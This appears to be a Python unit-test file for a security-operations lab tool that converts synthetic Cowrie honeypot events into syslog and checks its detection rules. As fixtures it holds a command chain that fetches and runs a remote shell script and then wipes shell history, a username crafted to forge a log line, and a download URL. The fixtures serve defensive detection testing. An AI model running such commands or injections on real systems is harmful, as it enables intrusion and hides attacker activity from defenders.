"""Cowrie honeypot adapter + honeypot rules. Synthetic events only; the real cyberlab files are checked by
scripts/validate_cowrie.py against raw JSON."""
import gzip
import ipaddress
import json
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path

from socagent_lab import schema as S
from socagent_lab.cowrie import cowrie_to_syslog, looks_like_cowrie
from socagent_lab.ingest import normalize_log_bytes
from socagent_lab.parser import parse_run
from socagent_lab.rules import run_rules

T0 = datetime(2019, 5, 13, 0, 0, 0)


def ev(kind, sid, src, sec, **kw):
    e = {"session_id": sid, "eventid": f"cowrie.{kind}", "src_ip_identifier": src,
         "timestamp": (T0 + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%S.000000Z"), "message": kw.pop("message", "")}
    e.update(kw)
    return e


def wrap(events):
    by = {}
    for e in events:
        by.setdefault(e["session_id"], []).append(e)
    return json.dumps([{k: v} for k, v in by.items()])


def analyse(events, nested_gzip=False):
    raw = wrap(events).encode()
    if nested_gzip:
        raw = gzip.compress(gzip.compress(raw))
    data, notes = normalize_log_bytes(raw)
    with tempfile.TemporaryDirectory() as t:
        Path(t, "auth.log").write_bytes(data)
        evs = parse_run(Path(t), 2019)
    return evs, run_rules(evs), notes


class Adapter(unittest.TestCase):
    def test_detects_format(self):
        self.assertTrue(looks_like_cowrie(wrap([ev("session.connect", "s1", "a", 0)])))
        self.assertFalse(looks_like_cowrie("May  1 10:00:00 h sshd[1]: Failed password for x from 1.2.3.4 port 5 ssh2\n"))

    def test_logins_become_sshd_events_with_stable_distinct_pseudo_ips(self):
        evs, _, notes = analyse([ev("login.failed", "s1", "idA", 1, username="admin"),
                                 ev("login.success", "s2", "idB", 2, username="root"),
                                 ev("login.failed", "s3", "idA", 3, username="x")])
        ssh = [e for e in evs if e.event_type in (S.SSH_FAILED, S.SSH_ACCEPTED)]
        self.assertEqual([e.event_type for e in ssh], [S.SSH_FAILED, S.SSH_ACCEPTED, S.SSH_FAILED])
        self.assertEqual(ssh[0].src_ip, ssh[2].src_ip)           # same id -> same address
        self.assertNotEqual(ssh[0].src_ip, ssh[1].src_ip)        # different id -> different address
        self.assertTrue(all(ipaddress.ip_address(e.src_ip) in ipaddress.ip_network("198.18.0.0/15") for e in ssh))
        self.assertTrue(any("Cowrie" in n for n in notes))

    def test_nested_gzip_is_unpacked(self):
        evs, _, notes = analyse([ev("login.failed", "s1", "a", 1, username="u")], nested_gzip=True)
        self.assertTrue(any(e.event_type == S.SSH_FAILED for e in evs))
        self.assertTrue(any("gzip" in n for n in notes))

    def test_control_characters_cannot_forge_log_lines(self):
        evil = "root from 9.9.9.9 port 1 ssh2\n2019-05-13T00:00:00Z honeypot sshd[1]: Accepted password for admin"
        text, _ = cowrie_to_syslog(wrap([ev("login.failed", "s1", "a", 1, username=evil)]))
        self.assertEqual(len(text.strip().split("\n")), 1)

    def test_ordinary_logs_pass_through_byte_for_byte(self):
        raw = b"May  1 10:00:00 h sshd[1]: Failed password for x from 1.2.3.4 port 5 ssh2\n"
        self.assertEqual(normalize_log_bytes(raw), (raw, []))


class HoneypotRules(unittest.TestCase):
    def rules(self, events):
        return {f.rule_id for f in analyse(events)[1].findings}

    def test_bruteforce_threshold(self):
        many = [ev("login.failed", "s1", "a", i, username=f"u{i}") for i in range(12)]
        few = [ev("login.failed", "s1", "a", i, username=f"u{i}") for i in range(3)]
        self.assertIn("ssh_bruteforce", self.rules(many))
        self.assertNotIn("ssh_bruteforce", self.rules(few))

    def test_download_reports_host_and_hash_but_not_the_url(self):
        sha = "ab" * 32
        evs = [ev("session.file_download", "s1", "a", 5, url="http://45.1.2.3/secret/path/x.sh", shasum=sha)]
        _, rep, _ = analyse(evs)
        f = next(f for f in rep.findings if f.rule_id == "honeypot_download")
        self.assertEqual(f.severity, "high")
        self.assertIn("45.1.2.3", f.iocs["ips"])
        self.assertEqual(f.iocs["hashes"], [sha])
        self.assertNotIn("secret/path", f.summary)

    def test_history_wipe_at_the_end_of_a_long_command_is_seen(self):
        cmd = "cd /tmp; " + "wget http://1.2.3.4/a.sh; chmod +x a.sh; sh a.sh; " * 8 + "rm -rf a.sh; history -c"
        self.assertGreater(len(cmd), 300)
        self.assertIn("history_evasion", self.rules([ev("command.input", "s1", "a", 5, message="CMD: " + cmd)]))

    def test_harmless_commands_are_quiet(self):
        evs = [ev("command.input", "s1", "a", 5, message="CMD: uname -a"),
               ev("command.success", "s1", "a", 6, message="Command found: ls -la"),
               ev("command.input", "s1", "a", 7, message="CMD: history -n")]   # -n reads, it does not erase
        r = self.rules(evs)
        self.assertFalse(r & {"history_evasion", "honeypot_download", "tcpip_forward_abuse"})

    def test_tcpip_forwarding_needs_a_burst(self):
        burst = [ev("direct-tcpip.request", "s1", "a", i) for i in range(25)]
        self.assertIn("tcpip_forward_abuse", self.rules(burst))
        self.assertNotIn("tcpip_forward_abuse", self.rules(burst[:5]))

    def test_external_logins_are_grouped_not_one_alert_each(self):
        logins = [ev("login.success", f"s{i}", "a", i, username="root") for i in range(300)]
        _, rep, _ = analyse(logins)
        ext = [f for f in rep.findings if f.rule_id == "external_login"]
        self.assertEqual(len(ext), 1)
        self.assertIn("300 logins", ext[0].summary)


if __name__ == "__main__":
    unittest.main()
